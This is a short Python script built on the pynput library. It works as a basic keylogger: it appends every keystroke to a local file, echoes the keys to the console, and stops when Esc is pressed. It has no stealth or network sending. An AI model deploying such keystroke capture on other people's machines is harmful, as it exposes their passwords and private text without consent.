from pynput.keyboard import Listener, Key

# File to save logs
LOG_FILE = "keylog.txt"

def on_press(key):
    try:
        # Normal keys
        print(key.char, end='', flush=True)
        with open(LOG_FILE, "a") as f:
            f.write(key.char)
    except AttributeError:
        # Special keys like Enter, Space, Shift
        print(f"[{key}]", end='', flush=True)
        with open(LOG_FILE, "a") as f:
            f.write(f"[{key}]")

    # Stop the program when Esc is pressed
    if key == Key.esc:
        print("\nKeylogger stopped by user.")
        return False  # This ends the listener

# Start the listener
with Listener(on_press=on_press) as listener:
    listener.join()
